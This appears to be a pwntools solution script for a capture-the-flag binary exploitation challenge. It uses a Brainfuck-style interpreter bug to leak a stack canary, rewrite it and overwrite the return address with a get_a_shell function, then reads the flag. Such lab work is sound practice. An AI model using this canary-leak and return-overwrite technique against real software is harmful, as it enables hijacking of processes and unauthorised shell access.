from pwn import *
import re

context.binary = './bof-level14'
context.log_level = 'info'

e = ELF('./bof-level14')
p = process('./bof-level14', stdin=PTY)


# exploit the program!

# ">" moves the data pointer to the right.
# Move forward far enough to reach the canary.

# ".>" prints the current byte, then moves right.
# Repeat 8 times to leak the full 8-byte canary.

# "<" moves back left to properly realign
# before overwriting values.

# ",>" reads a byte of input into memory, then moves right.
# Repeat 8 times to rewrite the correct canary value.

# ">" to move forward again toward the saved return address.

# ",>" to overwrite the saved return address with get_a_shell().

# "]" keeps execution looping so the program
# continues processing our controlled input.

addr_get_a_shell = p64(e.symbols['get_a_shell'])

payload  = b">" * 320
payload += b".>" * 8
payload += b"<" * 72
payload += b",>" * 8
payload += b">" * 32
payload += b",>" * 8
payload += b"]"

p.sendlineafter(b"bytes)\n", payload)

real_canary = p.recv(8)
#log.success(f"CANARY: {hex(u64(real_canary))}")

p.send(real_canary)
p.send(addr_get_a_shell)

#p.interactive()

# get the flag
sleep(0.5)
p.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', p.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
